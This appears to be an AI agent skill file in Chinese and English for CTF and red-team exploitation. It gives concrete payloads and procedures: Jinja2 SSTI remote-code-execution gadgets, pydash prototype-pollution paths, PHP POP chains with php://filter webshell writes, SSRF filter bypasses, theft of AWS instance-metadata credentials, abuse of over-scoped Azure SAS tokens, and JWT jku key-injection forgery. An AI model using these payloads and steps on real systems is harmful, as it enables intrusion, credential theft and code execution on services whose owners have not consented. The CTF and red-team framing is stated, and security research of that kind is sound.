---
name: lib-gadgets
description: >
  Library & runtime behavior notes for exploitation, sourced from the
  libraries' public source code and public technique literature (NOT from
  any benchmark). Read BEFORE attacking an unfamiliar library: pydash path
  parsing semantics and version protection matrix, Jinja2 SSTI gadgets,
  PHP unserialize POP-chain construction + php://filter write chains,
  Python http.cookies escape quirks, os.path.join absolute-path behavior,
  SSRF host-filter bypasses. When a library is not covered here, the rule
  is: read the installed library source FIRST (pip install +
  site-packages), never guess payloads. CTF + red team.
  Cloud plane (section 7): IMDS endpoint discovery, S3/Azure object
  storage listing & over-scoped SAS, URL-concat proxy query-smuggling,
  bootstrap material leaks (tfstate), device-code flow, JWT/JWKS jku
  injection — all public techniques.
---

# 库/运行时行为笔记(来源:各库公开源码与公开技术文献)

总纪律:**遇到不熟的库,第一步读它的源码,不是试 payload**。
本地复刻:`pip install <库>` 后直读 `site-packages/<库>/`,重点读
"输入字符串 → 解析成什么"的入口函数。本 skill 只记库的客观行为,
不记任何特定目标的解法。

## 1. pydash(原型链污染面)

**路径解析**(pydash/utilities.py,`RE_PATH_KEY_DELIM`,6.x~8.x 通用):
```python
RE_PATH_KEY_DELIM = re.compile(r"(?<!\\)(?:\\\\)*\.|(\[-?\d+\])")
```
含义:**偶数个反斜杠后面的点 = 分隔符;奇数个(典型 1 个)反斜杠+点 =
转义的字面点**。`unescape_path_key` 再把 `\\`→`\`、`\.`→`.`。

- 应用侧若过滤 `'.'` / `'_.'` 等子串,双反斜杠+点(`a\\.b` 运行时串)
  是既不含被滤子串、又会被正常切分的写法。
- 方括号 `a[b]` **不是** pydash 的路径分隔(与 JS lodash 不同):
  `__class__[__init__]` 整体是一个字面属性名,`set_` 可能静默无效。
- **假阳性警示**:调用方返回 success 不代表真的 set 进去了——pydash
  对未知路径会走 default_factory 创建键。必须有可观察副作用验证。

**版本防护差异**(以官方源码为准,接入前先看目标版本):

| 版本线 | restricted key 检查 |
|---|---|
| 8.x | 自 `__class__` 起即 KeyError |
| 6.x~7.x | 到 `__globals__` 才 KeyError |
| 更老 | 无检查,经典污染可达 |

**经典污染目标**(拿到应用源码后 grep 这些读点,反推污染面):
- `open(__file__)` 型路由 → 污染模块全局 `__file__` = 目标文件路径
- 框架 static 目录(Sanic `app.static(...)` 注册项)→ 任意文件读
- `SECRET_KEY` / `app.config` → 伪造会话
- 污染面清单法:对模块每个全局变量问一句"它被谁在何时读取"。

## 2. Jinja2 SSTI(渲染用户输入)

- 探针:`{{7*7}}`=49 / `{{7*'7'}}`=7777777(Jinja2);`${7*7}` 原样=非 Jinja
- `{{config}}` → 泄 SECRET_KEY/会话配置
- RCE gadget(公开通用,不依赖 import):
  `{{ lipsum.__globals__['os'].popen('id').read() }}`
  `{{ cycler.__init__.__globals__.os.popen('id').read() }}`
- 文件读:`{{ ''.__class__.__mro__[1].__subclasses__() }}` 找 file 包装类

## 3. PHP 反序列化(POP 链 + 上传审计)

**链构造四步**(源码可读时):
1. 找 `__destruct`/`__wakeup`(入口),看它调 `$this->X->method(...)`
2. method 所在类的该方法里再调 `$this->Y->...`
3. 汇到危险 sink:`file_put_contents`(任意写)/`call_user_func`/`include`
4. 中间类优先复用 SDK/文档里现成的(文档自带的类往往就是 gadget 库)

**内容审计(PHP 标签+函数黑名单)——错误回显枚举法**:
用 `tools/webprobe/blacklist.py` 对目标**现场画像**,勿依赖任何通用
清单——每个目标的黑名单不同,回显违规详情时一发探测即可拿全画像。

**通用通道:php://filter 写入**(公开技术):
`file_put_contents("php://filter/write=convert.base64-decode/resource=<webroot>/x.php", $content)`
载荷 base64 化后黑名单不可见。**对齐算术**:若写入内容是
`"前缀" . $payload . "后缀"` 结构,有效 base64 流 = 全串里的 b64 字符;
按前缀贡献的字符数补填充,使总长 ≡ 0 (mod 4),解码后 `<?php` 前的
垃圾字节只是回显文本,不影响执行。

## 4. Python http.cookies 解析怪癖

带引号的 Cookie 值支持反斜杠转义(**含八进制**):
`Cookie: user="a\073b"` → 服务器解析为 `a;b`(073 = `;`)。
同理 `\041`=`!`、`\100`=`@`;引号内才生效。应用若对 cookie 值做
特定字符黑名单/等值比较,转义形态是第一绕过方向。

## 5. os.path.join 绝对路径覆盖

`os.path.join("/base/dir", "/abs/path")` == `"/abs/path"` ——
第二参数是绝对路径时**直接丢弃 base**。日志/预览/下载类"文件名"
参数:先试绝对路径,再试 `../` 穿越(很多 WAF 只拦 `../`)。

## 6. SSRF host 过滤绕过(黑名单型)

对"host 关键字黑名单 + 字面私网 IP 拦截、不校验 DNS 解析"型过滤器:
- **十六进制 IP**:`0x7f000001`=127.0.0.1,`0x0a000001`=10.0.0.1
- **十进制整数**:`2130706433`=127.0.0.1;八进制 `0177.0.0.1`
- **URL 编码主机名**:`internal%2dapi`(黑名单看子串不命中,
  requests 解码 `%2d` 后正常连接)
- hex 字面量可整段扫容器 /16 定位服务,再定点打。

## 验证性收尾(铁律)

**"success" 回显 ≠ 利用成功**。每次"看似成功"的利用必须找可观察副作用
验证(文件内容变化/新端点出现/OOB 回调);无验证通道时先本地复刻
(pip 装同款库跑最小 reprodux)再打线上。

## 7. 云平面(公开技术,2026-10 追加)

### 元数据服务(IMDS)
- 云主机上的应用若有 SSRF/任意取 URL,元数据服务是第一目标:
  AWS `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>`
  返回临时 AccessKeyId/SecretAccessKey/Token。
- **端点不一定标准**:内网部署/模拟环境常用自定义主机名(如
  `http://imds:8080`)。先读应用的 status/config/debug 接口找端点情报,
  再打;直打 169.254 超时不代表无 IMDS。
- 拿到角色凭据后:用它访问同账号的存储/服务(权限常过宽)。

### 对象存储(S3 兼容 / Azure Blob)
- **列举优先于名字盲猜**:path-style 桶 `GET /<bucket>/?list-type=2`
  (或尾斜杠)直接回 ListBucketResult;桶内 README/runbook/清单的信息
  密度远高于桶名字典。工具:`cloudprobe.py s3ls/s3buckets/s3get`。
- **账户级 SAS 过权**:`sp=rwdlac&srt=sco` 的账户 SAS 可跨容器读——
  拿到一个容器的合法 SAS,先试别的容器。Azure 列举需容器形路径 +
  `?restype=container&comp=list`(路径里带 blob 段会被当 GetBlob)。
  工具:`cloudprobe.py azls/azget`。
- **URL 拼接型代理的 query-smuggle**:网关/签名门户若按
  `inner = base + path + "?" + fixed_query` 裸拼接,把完整查询
  (`?restype=container&comp=list&<SAS 各键>&`)注入可控 path 段、
  必填参数降级为哑值(`?sas=q`),即可调用任意内层 API。判定特征:
  注入 `?` 后报 Authorization**Failure**(参数被打碎)而非 404。
  工具:`fuzz.py --encode-paths --query-suffix 'sas=q'`。
- **引导材料是密码本**:tfstate(MINIO_ROOT_USER 类 resources/
  outputs)、docker-compose env、helm values、runbook——拿到任何只读
  凭据后,先找配置态文件再想提权。

### 联邦身份 / OAuth
- **设备码流**:devicecode 端点发起 → token 端点轮询;弱实现可能
  不校验用户审批,发起即得 token。
- **JWT 报错驱动指纹**:用畸形 token 逐项试探,验证器常主动泄露
  算法白名单("unsupported algorithm")、路径约束("jku must point
  to ...")——比猜协议快。工具:`jwtkit.py decode`。
- **jku 注入 + oct JWKS**:若 token header 的 jku 可指向可控存储
  (公开分享桶/上传点),上传自造 oct 对称键 JWKS,再自签 HS256
  token(jku/kid 对应),即完成联邦伪造。工具:
  `jwtkit.py jwks --secret S` → 上传 → `jwtkit.py forge --jku <URL>`。
- **JWT 载荷先 decode**:敏感字段(sensitive_data/凭据)常直接躺在
  payload;弱 HMAC 密钥用 `jwtkit.py crack --wordlist` 打。
